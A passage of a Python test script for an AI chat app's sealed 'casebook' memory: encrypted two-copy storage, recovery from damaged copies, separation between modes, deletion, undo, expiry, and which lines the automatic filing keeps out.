now = book_of("default")
check(FILE("default", "a").exists() and FILE("default", "b").exists() and now["rev"] > 5, "two copies")
text, held, _ = DISK.book(KEY["default"])
good = {x: FILE("default", x).read_bytes() for x in "ab"}
FILE("default", held[5]).write_bytes(b"FXPK1\nrubbish" + b"x" * 40)
check(json.loads(DISK.book(KEY["default"])[0])["rev"] == now["rev"] - 1, "one damaged: the other stands, one change back")
do(Phone(), "x", cb("save", name="Supplier", text="Closed on Mondays"))
check(json.loads(DISK.book(KEY["default"])[0])["rev"] >= now["rev"], "and it goes on from there")
for x in "ab":
    FILE("default", x).write_bytes(b"FXPK1\nrubbish" + b"x" * 40)
z = Phone()
z.say("x")
check(not offered(z) and "**Locked:** the casebook." in z.answer and FILE("default").read_bytes().startswith(b"FXPK1\nrubbish"), "both damaged: not offered, he is told, nothing written over")
z.say("y")
check("Locked" not in z.answer and "Locked" not in bm.bare("a\n\n" + bm.BOOK_LOCKED), "once")
newer = json.loads(text)
newer["v"], newer["rev"] = 2, 1
FILE("default", "a").write_bytes(good["a"])
DISK._write(FILE("default", "b"), DISK._book_box(KEY["default"]), json.dumps(newer))
z = Phone()
z.say("x")
check(not offered(z), "a book of a later version is left alone")
for x in "ab":
    FILE("default", x).write_bytes(good[x])
FILE("default", "b").replace(MEM / "aside")
FILE("default", "b").write_bytes(FILE("default", "a").read_bytes())
check(json.loads(DISK.book(KEY["default"])[0])["rev"] == json.loads(bm.RECORDS.disk._book_box(KEY["default"]).decrypt(good["a"][6:18], good["a"][18:], f"{DISK.room(KEY['default'])}|book-a.fxm".encode()))["rev"], "a copy put in the other's place does not open")
(MEM / "aside").replace(FILE("default", "b"))
blob = good["a"] + good["b"]
check(not any(w.encode(e) in blob for w in (BOOKMARK, "Deck plan") for e in ("utf-8", "utf-16-le")), "sealed: no word of it in the files")
check(DISK.room(KEY["default"]) and DISK.book(KEY["stranger"]) == ("", "", False), "another key has another book")

# ---- two at once
one, two = Phone(), Phone()
one.say("x")
two.say("x")
books = [bm.RECORDS.casebook(p.record(), False) for p in (one, two)]
n = book_of("default")["next"]
threads = [threading.Thread(target=lambda k=k, b_=b_: [b_.handle({"action": "save", "name": f"Race {k}", "about": "race", "text": f"lap number {k} {j}"}) for j in range(8)])
           for k, b_ in enumerate(books)]
[t.start() for t in threads]
[t.join() for t in threads]
check(book_of("default")["next"] == n + 16 and len(current("default", "Race 0")) == len(current("default", "Race 1")) == 8, "two chats write at once: nothing is lost")

# ---- the modes
s = Phone("private", 2)
do(s, "x", cb("save", name="Deck plan", about="something else", text=f"secret {BOOKMARK} one"))
check(current("private", "Deck plan") == [f"secret {BOOKMARK} one"] and "secret" not in str(current("default", "Deck plan")), "one name, two modes, two books")
check("Supplier" not in s.saw[0][0]["content"] and "Nothing in the casebook" in do(s, "x", cb("find", text="supplier")), "nothing of another mode is seen")
do(s, "x", cb("save", name="Deck plan", text="goes to [[Supplier]]"))
check("Links:" not in do(s, "x", cb("open", name="Deck plan")), "a link to a name in another mode leads nowhere")
s2 = Phone("private", 2)
do(s2, "x", cb("save", name="Deck plan", text="from the second chat"))
do(s2, "x", cb("save", name="Holiday", about="where to go", text="from the second chat too"))
line = bm._find(book_of("private"), "Deck plan")[1]["lines"][0]["l"]
do(s2, "I say a third wording", cb("save", name="Deck plan", text="I say a third wording", replaces=line))


def forget_with(phone, vault=True):
    sent = []

    async def send(obj):
        sent.append(obj)
    asyncio.run(fd._op_forget_chat({"chats": [phone.id], **({"vault": {r: WIRE[r] for r in phone.been}} if vault else {})}, send, "p1"))
    return sent[0]


def raw_books(room):
    """What is in both copies, opened."""
    r = DISK.room(KEY[room])
    return "".join(DISK._book_box(KEY[room]).decrypt(b_[6:18], b_[18:], f"{r}|book-{x}.fxm".encode()).decode()
                   for x in "ab" if FILE(room, x).exists() for b_ in [FILE(room, x).read_bytes()])


s.say("look", ([cb("open", name="Deck plan")], "ok"))
check("[[Holiday]]" in s.read(), "it is in the index of the other chat")
said = forget_with(s2)
check(said["forgot_chats"] == [s2.id] and said["casebook"] == {"removed": 3}, f"deleting a chat in a sealed mode takes its lines: {said}")
check("second chat" not in raw_books("private") and "third wording" not in raw_books("private") and "Holiday" not in raw_books("private"), "out of both copies and out of what can be undone, names too")
check(f"secret {BOOKMARK} one" in current("private", "Deck plan"), "what they had replaced stands again")
s.say("after")
check("Holiday" not in s.read() and front_word() == "casebook", "and the index in front of the other chat is made anew")
bm.RECORDS.gone_at.clear()
s3 = Phone("private", 2)
do(s3, "x", cb("save", name="Later", about="x", text="third chat fact"))
said = forget_with(s3, vault=False)
check("casebook" not in said and said["forgot_chats"] == [s3.id] and "third chat fact" in raw_books("private"), "no key with the deletion: it is owed")
restart()
s.say("back")
check("Later" not in s.read() and "third chat fact" not in raw_books("private") and not DISK.owed(KEY["private"]), "and paid before the book is read again")
dd = Phone()
do(dd, "x", cb("save", name="Stays", about="x", text="learned in default"))
said = forget_with(dd)
check("casebook" not in said and current("default", "Stays") == ["learned in default"], "what was learned in Default outlives its chat")
e = Phone()
check("no longer kept here: this line is the only copy" in do(e, "x", cb("open", line=bm._find(book_of("default"), "Stays")[1]["lines"][0]["l"])), "and says that it is the only copy")

# ---- a chat that goes up: a deletion for the mode it leaves
u = Phone("open", 1)
do(u, "x", cb("save", name="Undermost", about="x", text="said in open mode"))
number = book_of("open")["change"] - 1
u.room, u.level = "private", 2
u.been.append("private")
u.say("up")
check(book_of("open")["entries"] == {} and "said in open mode" not in raw_books("open"), "its lines leave the sealed mode it came from")
check(bm.BOOK_LEFT in u.read() and "Undermost" not in u.saw[0][0]["content"] and u.record().moved, "and its old numbers mean nothing in the new one")
said = do(u, f"undo {number}", cb("undo", change=number))
check("came from another mode" in said, f"so a number alone is not undone there: {said}")
w = Phone("default", 0)
do(w, "x", cb("save", name="Kept", about="x", text="said in default mode"))
w.room, w.level = "private", 2
w.been.append("private")
restart()
w.say("up")
check(current("default", "Kept") == ["said in default mode"] and w.record().moved and bm.BOOK_LEFT in w.read(), "Default's stay; after a restart too the numbers are dead")

# ---- the same message again
r_ = Phone("private", 2)
r_.say("note it", ([cb("save", name="Twice", about="x", text="first wording of it")], "ok"), keep=False)
same_id = r_.payload["messages"][-1]["id"]
r_.k -= 1
r_.say("note it", ([cb("save", name="Twice", about="x", text="second wording of it")], "ok"))
check(r_.payload["messages"][-1]["id"] == same_id and current("private", "Twice") == ["second wording of it"], "an answer that is replaced takes what it saved with it")

pl = Phone()
pl.say("x", ([cb("save", name="Planned", about="x", text="said beside a picture"), ("make_image", {"prompt": "a lake", "explicit": False})],))
plan = next(f_["v"] for f_ in pl.frames if f_["t"] == "plan")
check("**Casebook " in plan["say"] and "Planned: said beside a picture" in plan["say"], f"in an answer that ends in a picture the line is in the plan's words: {plan['say']!r}")

# ---- a save during a deletion, a carried answer after a move, a disk that takes nothing
k = Phone("private", 2)
k.say("x")
late = bm.RECORDS.casebook(k.record(), False)
forget_with(k)
check(late.handle({"action": "save", "name": "Late", "about": "x", "text": "written too late"})[0] == bm.BOOK_SHUT and current("private", "Late") is None, "a deleted chat writes nothing")
bm.RECORDS.gone_at.clear()
k = Phone("open", 1)
k.say("x")
late = bm.RECORDS.casebook(k.record(), False)
bm.RECORDS.move(k.chat, "private")
k.record().key = KEY["private"]
check(late.handle({"action": "find"})[0] == bm.BOOK_SHUT, "an answer begun below reads nothing above")
g = Phone()
g.say("x")
kept_write, DISK._write = DISK._write, lambda *a_: (_ for _ in ()).throw(OSError("full"))
n = book_of("default")["rev"]
said, _, shown_ = bm.RECORDS.casebook(g.record(), False).handle({"action": "save", "name": "Stays", "text": "no room for it"})
del DISK._write
check("could not be read or written" in said and not shown_ and book_of("default")["rev"] == n, "a full disk: nothing is claimed or shown")

# ---- the phone's screen (12-25)
def ask(action="list", mode="default", vault=True, **more):
    """One request of the screen, as handle() passes it on: (the casebook it answers with, or None; the error he is shown)."""
    p, got = {"action": action, "mode": mode, **({"vault": {mode: WIRE[mode]} if vault is True else vault} if vault else {}), **more}, []
    try:
        fd.JOBS["casebook"](p, got.append, threading.Event())
    except fd.UserFacing as e_:
        return None, str(e_)
    check("vault" not in p and len(got) == 1 and got[0]["t"] == "info", "one frame, and the key is taken out of the request")
    return got[0]["casebook"], ""


def by_name(seen, name):
    return next((e_ for e_ in seen["entries"] if e_["name"] == name), None)


check("casebook" in fd.IMMEDIATE and "casebook" not in fd.QUEUED_OPS and fd._phone_config_for_send().get("casebook") == 1, "the op, and the mark for the app")
TUNE["chat_record"] = 0
check("casebook" not in fd._phone_config_for_send() and ask()[0]["state"] == "locked", "without records: no mark, and nothing is opened")
TUNE.clear()
c1 = Phone()
do(c1, "cedar boards", cb("save", name="Screen plan", about="the new deck", text="cedar boards"))
one_ = book_of("default")["change"] - 1
low = bm._find(book_of("default"), "Screen plan")[1]["lines"][0]["l"]
do(c1, "composite boards", cb("save", name="Screen plan", text="composite boards", kind="decided", replaces=low))
do(c1, "x", cb("save", name="Screen plan", text="ask [[Supplier]] or [[Nobody]]", kind="open"))
top = book_of("default")["next"] - 1
do(c1, "x", cb("save", name="Screen permits", about="the town", text="needs a drawing"))
seen_, why_ = ask()
row = by_name(seen_, "Screen plan")
check(not why_ and seen_["mode"] == "default" and seen_["state"] == "open" and "entry" not in seen_ and "done" not in seen_
      and len(seen_["entries"]) == len(book_of("default")["entries"]) and seen_["entries"][0]["name"] == "Screen permits", f"the list: every entry, the latest first: {why_}")
check({k: row[k] for k in ("about", "count", "open", "outside")} == {"about": "the new deck", "count": 2, "open": 1, "outside": False}
      and row["date"] == datetime.date.today().isoformat() and isinstance(row["id"], str), f"an entry's row: {row}")
mine_ = [c_ for c_ in seen_["changes"] if "Screen plan" in c_["text"]]
check([c_["undo"] for c_ in mine_] == [True, True, False] and mine_[-1]["n"] == one_ and "(was: cedar boards)" in mine_[1]["text"]
      and [c_["n"] for c_ in seen_["changes"]] == sorted((c_["n"] for c_ in seen_["changes"]), reverse=True), "the changes, the newest first; one under a newer one can't be undone yet")
for c_ in seen_["changes"]:                              # the mark is what undo_change would say
    try:
        ok_ = bool(bm.undo_change(book_of("default"), c_["n"]))
    except bm._No as e_:
        ok_ = "another entry called" in str(e_)
    if ok_ != c_["undo"]:
        check(False, f"undo of {c_}")
rev_ = book_of("default")["rev"]
one_entry = ask("open", id=row["id"])[0]["entry"]
check(book_of("default")["rev"] == rev_, "looking changes nothing")
check([(x["text"], x["kind"], x["mine"], x["replaced"]) for x in one_entry["lines"]] == [("composite boards", "decided", True, 0),
      ("ask [[Supplier]] or [[Nobody]]", "open", False, 0), ("cedar boards", "fact", True, one_entry["lines"][0]["n"])], f"an entry opened: now, open, replaced: {one_entry['lines']}")
check(one_entry["links"] == {"Supplier": bm._find(book_of("default"), "Supplier")[0]} and one_entry["changes"] == [c_["n"] for c_ in mine_], "its links and its changes")
check("entry" not in ask("open", id="e99999")[0] and "entry" not in ask("open", id=["x"])[0], "an entry that isn't there")

now_ = one_entry["lines"][0]["n"]
seen_, _ = ask("remove", id=row["id"], lines=[now_])
check([x["n"] for x in seen_["entry"]["lines"]] == [top] and seen_["changes"][0]["n"] == seen_["done"]
      and seen_["changes"][0]["text"] == "removed 1 line from Screen plan: composite boards", f"a line goes with what it had replaced: {seen_['changes'][0]}")
c1.say("after the phone")
check(front_word() == "casebook", "and the index in front of a chat is made anew")
back_ = ask("undo", id=row["id"], change=seen_["done"])[0]
check([x["text"] for x in back_["entry"]["lines"]] == [x["text"] for x in one_entry["lines"]] and back_["done"] == seen_["done"] + 1
      and next(c_ for c_ in back_["changes"] if c_["n"] == seen_["done"]) | {"date": ""} == {"n": seen_["done"], "date": "", "text": seen_["changes"][0]["text"], "undone": True, "undo": False},
      "undone from the phone: both lines are back")
gone_ = ask("remove", id=row["id"])[0]
check("entry" not in gone_ and by_name(gone_, "Screen plan") is None and gone_["changes"][0]["text"] == "removed Screen plan", "an entry whole")
check("no entry called Screen plan" in do(c1, "x", cb("open", name="Screen plan")), "a chat finds it no more")
restart()
check(by_name(ask("undo", change=gone_["done"])[0], "Screen plan")["count"] == 2, "undone after a restart, without a chat")
rev_ = book_of("default")["rev"]
for call_ in (dict(action="undo", change=99999), dict(action="undo", change="x"), dict(action="undo"), dict(action="undo", change=gone_["done"]), dict(action="undo", change=one_),
              dict(action="remove"), dict(action="remove", id="e99999"), dict(action="remove", id=row["id"], lines=[]), dict(action="remove", id=row["id"], lines=[99999]),
              dict(action="remove", id=row["id"], lines=[top, 99999]), dict(action="remove", id=row["id"], lines=["x"]), dict(action="remove", id=row["id"], lines="all"), dict(action="wipe")):
    got_ = ask(**call_)
    check(got_[0] is None and got_[1] and book_of("default")["rev"] == rev_, f"not done, said, nothing changed: {call_} {got_[1]!r}")

# one mode only
s9 = Phone("private", 2)
do(s9, "x", cb("save", name="Hidden plan", about="x", text=f"only here {BOOKMARK}"))
check("Hidden plan" not in json.dumps(ask()[0]) and by_name(ask(mode="private")[0], "Hidden plan") and by_name(ask(mode="private")[0], "Screen plan") is None, "nothing of another mode")
for mode_, vault_ in (("private", None), ("private", {"default": WIRE["default"]}), ("private", {"private": "short"}), ("", {"default": WIRE["default"]})):
    got_ = ask(mode=mode_, vault=vault_)[0]
    check(got_["state"] == "locked" and not got_["entries"] and not got_["changes"], f"without that mode's key: {mode_!r}")
both = ask(mode="private", vault={r: WIRE[r] for r in ("default", "private")}, action="remove", id=by_name(ask(mode="private")[0], "Hidden plan")["id"])[0]
check(both["mode"] == "private" and by_name(both, "Hidden plan") is None and by_name(ask()[0], "Screen plan"), "a second key changes nothing in its book")
check(ask("undo", mode="private", change=both["done"])[0]["entries"], "(back)")
forget_with(s9, vault=False)
check("Hidden plan" not in json.dumps(ask(mode="private")[0]) and "only here" not in raw_books("private"), "what a deleted chat owed goes before the screen shows anything")
bm.RECORDS.gone_at.clear()

# beside a chat that is saving; a disk that takes nothing; a damaged book
sv = Phone()
sv.say("x")
writer_ = bm.RECORDS.casebook(sv.record(), False)
t_ = threading.Thread(target=lambda: [writer_.handle({"action": "save", "name": "Screen plan", "text": f"added meanwhile {j_}"}) for j_ in range(8)])
t_.start()
ask("remove", id=by_name(ask()[0], "Screen permits")["id"])
t_.join()
check(sum("added meanwhile" in x for x in current("default", "Screen plan")) == 8 and current("default", "Screen permits") is None, "a removal while a chat saves: neither is lost")
kept_write, DISK._write = DISK._write, lambda *a_: (_ for _ in ()).throw(OSError("full"))
n = book_of("default")["rev"]
got_ = ask("remove", id=row["id"])
del DISK._write
check(got_[0] is None and "Nothing was changed" in got_[1] and book_of("default")["rev"] == n and current("default", "Screen plan"), "a full disk: he is told, and it is still there")
aside_ = {x: FILE("default", x).read_bytes() for x in "ab"}
for x in "ab":
    FILE("default", x).write_bytes(b"FXPK1\nrubbish" + b"x" * 40)
check(ask()[0]["state"] == "locked" and ask("remove", id=row["id"])[0].get("done") is None and FILE("default").read_bytes().startswith(b"FXPK1\nrubbish"), "both copies damaged: locked, nothing written over")
for x in "ab":
    FILE("default", x).write_bytes(aside_[x])

# ---- time: 30 days
real_date = datetime.date


class Later(datetime.date):
    @classmethod
    def today(cls):
        return real_date.today() + datetime.timedelta(days=31)


check("undo" in book_of("default") and book_of("default")["undo"] and any(x["old"] for e in book_of("default")["entries"].values() for x in e["lines"]), "before")
bm.datetime.date, TUNE["casebook_undo_days"] = Later, 60
bm.RECORDS.undo_days = 30.0
try:
    check(ask()[0]["changes"] and book_of("default")["undo"], "the owner's own number of days counts from the first request on, not from the first chat")
finally:
    bm.datetime.date, bm.RECORDS.undo_days = real_date, 30.0
    TUNE.clear()
bm.datetime.date = Later
try:
    old = book_of("default")
finally:
    bm.datetime.date = real_date
check(not old["undo"] and not any(x["old"] for e in old["entries"].values() for x in e["lines"]) and old["entries"], "after 30 days what was replaced, and what could be undone, is gone")
check("composite, not cedar" not in raw_books("default"), "out of both copies")

# ---- a chat that ages out of a sealed mode
q = Phone("private", 2)
do(q, "x", cb("save", name="Aged", about="x", text="only from that chat"))
os.utime(q.file(), (time.time() - 31 * 86400,) * 2)
os.utime(FILE("private"), (time.time() - 90 * 86400,) * 2)
DISK.age(30)
check(not q.file().exists() and FILE("private").exists() and current("private", "Aged") is None, "a sealed chat that ages out takes its lines; the book itself does not age")

# ---------------------------------------------------------------- 11. filing by itself (12-25)
was_ = fd.LLAMA.running, fd.LLAMA.port, fd._model_settings, fd.GPU, getattr(fd.LLAMA, "key", None)
fd.GPU, fd.LEFT_AT = Card(), None
fd.LLAMA.running, fd.LLAMA.port = (lambda: True), 1
fd.LLAMA.key = "start-20"
restart()
bm.RECORDS.gone_at.clear()


class Filer(Writer):
    """The quiet model: every message becomes a line; `rows(new, text)` chooses from the new lines, {number: words}."""

    def __init__(self, choose=lambda new, text: "none", kind="fact"):
        super().__init__(lambda text: re.sub(r"\| fact \|", f"| {kind} |", every(text)))
        self.choose, self.weighings, self.hold = choose, [], None

    def __call__(self, p, emit, cancel, port):
        if p["instructions"] != bm.FILING_SYSTEM:
            return super().__call__(p, emit, cancel, port)
        check(p["_filing"] and p["_slot"] == fd.PROMPT_SLOT and p["think"] is False, "asked as the lines are: lowest effort, a conversation of its own")
        text = p["messages"][0]["text"]
        self.weighings.append(text)
        if self.hold:
            self.hold(cancel)
        rows = text.split("NEW LINES OF THE CHAT\n")[1]
        return self.choose({int(n): w for n, w in re.findall(r"^(\d+)\. \w+(?:, outside)?, \w+: (.*)$", rows, re.M)}, text), []


def ticking(filer, then=lambda: None):
    """One half-minute check, with `then` while it runs, to its end."""
    fd._model_settings = lambda repo=None, pack=None: {"start": START}
    try:
        return writing(filer, lambda: (fd._filing_tick(), then(), ended())[0])
    finally:
        fd._model_settings = was_[2]


def quiet(phone, filer, begun=True):
    """The chat is left alone, and the half-minute check comes by."""
    if phone.record():
        phone.record().at -= 1000
    got = ticking(filer)
    check(got is begun, f"begun: {got}")
    return filer


def pick(words, entry, about="-", replaces="-"):
    return lambda new, text: "\n".join(f"{n} | {entry} | {about} | {replaces}" for n, w in new.items() if words in w) or "none"


def marks(phone):
    return [x["book"] if not isinstance(x.get("book"), dict) else "waits" for x in phone.record().lines if "book" in x]


ON = {"memory": MEMORY}
fa = Phone()
fa.say("The deck will be steel with composite boards", **ON)
fa.say("Nice weather today", **ON)
w = quiet(fa, Filer(pick("steel", "Terrace", "the terrace at the back")))
check(len(w.weighings) == 1 and "steel with composite" in w.weighings[0] and "INDEX OF THE CASEBOOK" in w.weighings[0], "a quiet chat's lines are weighed")
check(marks(fa) == ["waits", False], f"one chosen, one not: {marks(fa)}")
quiet(fa, Filer(), begun=False)
other = Phone()
said = do(other, "x", cb("find", text="steel terrace"), **ON)
check("will be steel" not in said and "Terrace" not in other.saw[0][0]["content"] and "There is no entry called Terrace" in do(other, "x", cb("open", name="Terrace"), **ON)
      and not any(e_["name"] == "Terrace" for e_ in ask()[0]["entries"]), "a proposal is in no index, find, open or screen")
check(fa.file().exists() and b"Terrace" not in fa.file().read_bytes(), "in the chat's record, sealed")
restart()
fa.say("stopped", ([cb("find", text="x")], "ok"), keep=False, **{**ON, "memory": {**MEMORY, "auto": False}})
check(current("default", "Terrace") is None and marks(fa) == ["waits", False], "it waits while Save Automatically is off")
fa.say("locked", keep=False, memory={**MEMORY, "locked": True})
fa.say("no memory", keep=False)
TUNE["casebook_file_most"] = 0
fa.say("setting", keep=False, **ON)
TUNE.clear()
check(current("default", "Terrace") is None and marks(fa) == ["waits", False], "locked, without memories, or by the setting: it waits")
real_run = ba.run


def stopping(msgs, tools, turn, search, read, lookup, emit, cancel, *a_, **k_):
    got = real_run(msgs, tools, turn, search, read, lookup, emit, cancel, *a_, **k_)
    cancel.set()
    return got


ba.run = stopping
fa.say("stopped", keep=False, **ON)
ba.run = real_run
check(current("default", "Terrace") is None and marks(fa) == ["waits", False] and "Casebook" not in fa.answer, "a stopped answer leaves it waiting")
n = book_of("default")["change"]
fa.say("And so on", **ON)
check(f"**Casebook {n}:** Terrace: The deck will be steel with composite boards" in fa.answer and fa.answer.startswith("ok"), f"it goes in under an answer that shows it: {fa.answer!r}")
x = bm._find(book_of("default"), "Terrace")[1]["lines"][0]
check(x["chat"] == fa.chat and x["m"] == fa.history[0]["id"] and x["me"] and not x["out"], "with the message it came from; word for word his is his")
check(marks(fa) == ["default", False] and bm.bare(fa.answer) == "ok", "once, and never as the model's own words")
fa.say("more", **ON)
check("**Casebook " not in fa.answer and "[[Terrace]] the terrace at the back" in fa.saw[0][-1]["content"], "from then on it is in the index")
check(do(fa, f"undo {n}", cb("undo", change=n), **ON).startswith("Undone") and current("default", "Terrace") is None, "undone by its number")

# ---- a thing taken out is not filed again, also from a record that was lost
bm.RECORDS.drop(fa.chat)
fa.file().unlink()
fa.say("hello again", **ON)
quiet(fa, Filer(pick("steel", "Terrace", "the terrace at the back")))
check("waits" in marks(fa), "weighed again, the record being new")
fa.say("so", **ON)
check(current("default", "Terrace") is None and "**Casebook " not in fa.answer, "but what was taken out stays out")

# ---- what it may take the place of
fb = Phone()
do(fb, "gate paint is dark green", cb("save", name="Gate", about="the garden gate", text="gate paint is dark green"), **ON)
do(fb, "x", cb("save", name="Gate", text="Gate hinges come from the old barn"), **ON)
mine_, its = (y["l"] for y in bm._find(book_of("default"), "Gate")[1]["lines"])
do(fb, "Gate paint will be black after all, says my wife", ("look_back", {"message": 1}), **ON)
do(fb, "Gate hinges are new brass ones", ("look_back", {"message": 1}), **ON)
fb.say("ok then", **ON)
w = quiet(fb, Filer(lambda new, text: "\n".join(f"{n_} | wrong name | - | {mine_ if 'paint' in w_ else its}" for n_, w_ in new.items() if "black" in w_ or "brass" in w_)))
check(f"{mine_}. [[Gate]] me, fact: gate paint is dark green" in w.weighings[0] and f"{its}. [[Gate]] you" in w.weighings[0], "it is shown the lines of the casebook that share words")
fb.say("go on", **ON)
now = current("default", "Gate")
check("gate paint is dark green" in now and any("black" in y for y in now) and "(beside: gate paint is dark green)" in fb.answer, f"his words are never displaced: {now}")
check("Gate hinges come from the old barn" not in now and "(was: Gate hinges come from the old barn)" in fb.answer, "its own older line is, and a line it replaces names the entry")

# ---- refused, and never tried again
fc = Phone()
FACTS = {"auto": True, "notes": [note("A", "Married to Carla since 2011")]}
for t_ in ("Married to Carla", "the safe pin is 4821", "gate paint is dark green", "The shed gets a flat roof"):
    fc.say(t_, memory=FACTS)
fc.say("and", memory=FACTS)
quiet(fc, Filer(lambda new, text: "\n".join(f"{n_} | Shed | the new shed | -" for n_, w_ in new.items() if w_ != "ok")))
fc.say("next", memory=FACTS)
check(current("default", "Shed") == ["The shed gets a flat roof"] and "waits" not in marks(fc) and fc.answer.count("**Casebook ") == 1, f"a memory, a password and what is there already stay out: {current('default', 'Shed')}")

# ---- the most under one answer; the rest wait
fe = Phone()
for k_ in range(5):
    fe.say(f"Shelf number {k_} is made of oak", **ON)
fe.say("and", **ON)
quiet(fe, Filer(pick("Shelf", "Shelves", "the shelves in the hall")))
TUNE["casebook_file_most"] = 3
fe.say("one", **ON)
check(len(current("default", "Shelves")) == 3 and marks(fe).count("waits") == 2, "three, by the setting")
fe.say("two", **ON)
check(len(current("default", "Shelves")) == 5 and marks(fe).count("waits") == 0, "then the rest")
TUNE.clear()

# ---- odd answers, and stopping
fg = Phone()
untaken = lambda: not any("pump" in y["text"] and "book" in y for y in fg.record().lines)  # noqa: E731
fg.say("The pump sits in the cellar", **ON)
fg.say("and", **ON)
w = quiet(fg, Filer(lambda new, text: "Sure, I will."))
check(len(w.weighings) == 2 and untaken(), "words that can't be used: asked twice, nothing taken")
quiet(fg, Filer(), begun=False)
fg.say("again", **ON)
w = Filer(lambda new, text: f"99 | Pump | x | -\n{min(new)} | Pump | - | -\n{min(new)} | {'n' * 41} | x | -")
quiet(fg, w)
check(len(w.weighings) == 2 and untaken(), "a line that isn't there, a new entry without what it is for, a name too long")
fg.say("again", **ON)
w = Filer(pick("pump", "Pump", "the pump"))
w.hold = block
fg.record().at -= 1000


def cut_short():
    end_ = time.monotonic() + 5
    while not w.weighings and time.monotonic() < end_:
        time.sleep(0.01)
    fd._filing_stop()
    check(w.weighings and ended() and untaken() and fg.record().tired != fg.record().next_n, "a message of his ends it; nothing half done")


check(ticking(w, cut_short), "begun")
quiet(fg, Filer(pick("pump", "Pump", "the pump")))
check(marks(fg).count("waits") == 1, "and it is taken up again")
fg.record().tired = 0
fg.say("x " * 13_000, **ON)
fg.say("and", **ON)
w = Filer()
check(ticking(w) and not w.weighings, "a full piece of a chat he is writing in: lines only")
quiet(fg, w)
check(w.weighings, "weighed when it is quiet")

# ---- off, and what it costs
fh = Phone()
fh.say("The fence is 40 metres long", memory={"auto": False, "notes": []})
fh.say("and", memory={"auto": False, "notes": []})
w = quiet(fh, Filer())
check(w.asked and not w.weighings, "Save Automatically off: lines, but nothing is weighed")
quiet(fh, Filer(), begun=False)

# ---- text from outside
fo = Phone()
fo.say("look it up", ([WEB], "The site says boards are 12 a foot"), **ON)
fo.say("I will order teak", **ON)
fo.say("and", **ON)
quiet(fo, Filer(lambda new, text: "\n".join(f"{n_} | Boards | what to buy | -" for n_, w_ in new.items() if "teak" in w_ or "12 a" in w_)))
fo.say("so", **ON)
e_ = bm._find(book_of("default"), "Boards")[1]
check(e_["out"] and [(y["me"], y["out"]) for y in e_["lines"]] == [(True, False)] and "12 a foot" not in fo.answer, "what a look-up said is not filed by itself; his own words are")
w = Phone()
w.say("teak boards", **ON)
w.say("and", **ON)
f_ = quiet(w, Filer())
check("[[Boards]]" not in f_.weighings[0].split("NEW LINES")[0], "and is not shown to the model that chooses")

# ---- the modes: going up, deleting, the same message again
fu = Phone("open", 1)
fu.say("The boat gets a new mast", **ON)
fu.say("The boat gets a red sail", **ON)
fu.say("and", **ON)
quiet(fu, Filer(pick("mast", "Boat", "the boat")))
fu.say("then", **ON)
check(current("open", "Boat") == ["The boat gets a new mast"], "filed in its own mode")
fu.room, fu.level = "private", 2
fu.been.append("private")
fu.say("up", **ON)
check(current("open", "Boat") is None and marks(fu) == [], "gone from the mode it left; its lines are weighed again")
quiet(fu, Filer(pick("mast", "Boat", "the boat")))
fu.say("then", **ON)
check(current("private", "Boat") == ["The boat gets a new mast"], "and filed above")
fw = Phone()
fw.say("The tent is for four people", **ON)
fw.say("The tent is orange", **ON)
fw.say("and", **ON)
quiet(fw, Filer(pick("four", "Tent", "the tent")))
fw.say("then", **ON)
quiet(fw, Filer(pick("then", "Tent", "the tent")))
fw.room, fw.level = "private", 2
fw.been.append("private")
restart()
fw.say("up", **ON)
check(current("default", "Tent") == ["The tent is for four people"] and set(marks(fw)) == {"default"} and "**Casebook " not in fw.answer, "Default keeps its line, nothing chosen below comes along")
fx = Phone("private", 2)
fx.say("The well is nine metres deep", **ON)
fx.say("and", **ON)
quiet(fx, Filer(pick("well", "Well", "the well")))
forget_with(fx)
check(fx.record() is None and not fx.file().exists() and current("private", "Well") is None, "deleted: the proposal goes with the chat")
bm.RECORDS.gone_at.clear()
fd.LLAMA.running, fd.LLAMA.port, fd.LLAMA.key = (lambda: True), 1, "start-20"      # (deleting it stopped the engine)

fr = Phone("private", 2)
fr.say("The canoe is green", **ON)
fr.say("and", **ON)
quiet(fr, Filer(pick("canoe", "Canoe", "the canoe")))
fr.say("then", **ON)
check(current("private", "Canoe") == ["The canoe is green"], "filed")
fr.history, fr.k = [], 0
fr.say("The canoe is green", **ON)
check(current("private", "Canoe") is None and marks(fr) == [], "the first message sent again: what came from it goes, and is weighed again")
fr.say("and", **ON)
quiet(fr, Filer(pick("canoe", "Canoe", "the canoe")))
fr.say("then", **ON)
check(current("private", "Canoe") == ["The canoe is green"], "and comes back")

# ---- only what is settled, on his words (12-25)
def lines_of(rows):
    """A quiet model that writes these lines, {words of a message: (kind, text)}, and chooses every line it is shown."""
    f = Filer(lambda new, text: "\n".join(f"{n_} | Settled | what was settled | -" for n_ in new) or "none")
    f.rows = lambda text: "\n".join(f"{n_} | {rows[k][0]} | {rows[k][1]} | -" for n_, w_ in re.findall(r"^\[(\d+)\] (?:me|you): (.*)", text, re.M)
                                    for k in rows if k in w_) or "none"
    return f


def settles(talk, rows):
    """What is filed by itself of a chat: [(his message, the answer)]."""
    c_ = Phone()
    for his, its_ in talk:
        c_.say(his, (its_,), **ON)
    c_.say("and", **ON)
    quiet(c_, lines_of(rows))
    was = set(current("default", "Settled") or [])
    c_.say("then", **ON)
    return [y for y in current("default", "Settled") or [] if y not in was]


FETCH = "The Nova voice is missing. The code reads voice files on disk and has no download step."
STEPS = "I'll read the present voice tests, then add a careful download for stock voices."
for kind_ in ("fact", "done", "plan", "open"):
    check(settles([("get the Nova voice for me", FETCH), ("hm", STEPS)], {"Nova voice is": (kind_, FETCH), "present voice": (kind_, STEPS)}) == [],
          f"its own findings and steps are not filed ({kind_})")
check(settles([("get the Nova voice", FETCH), ("yes, do that", STEPS), ("ok", "Done.")], {"Nova voice is": ("fact", FETCH), "present voice": ("plan", STEPS)}) == [],
      "nor when he told it to go on")
check(settles([("fetch the voice file", "ok")], {"fetch the": ("fact", "The code reads voice files already stored and lacks a download step")}) == [],
      "nor under the number of a message of his that doesn't say it")
check(settles([("The pergola will be larch", "ok")], {"pergola": ("decided", "The pergola will be larch")}) == ["The pergola will be larch"], "a decision he stated is")
OFFER = "Use slate tiles for the porch roof."
check(settles([("what for the porch?", OFFER), ("yes, do that", "ok")], {"slate": ("decided", "Slate tiles for the porch roof")})
      == [f'Slate tiles for the porch roof ("{OFFER}")'], "a decision he said yes to is")
OFFER = "Use copper gutters along the veranda."
check(len(settles([("and the veranda?", OFFER), ("yes, do that", "ok")], {"yes, do": ("decided", "copper gutters along the veranda")})) == 1, "also as a line of his yes")
OFFER = "Use bamboo screens beside the pond."
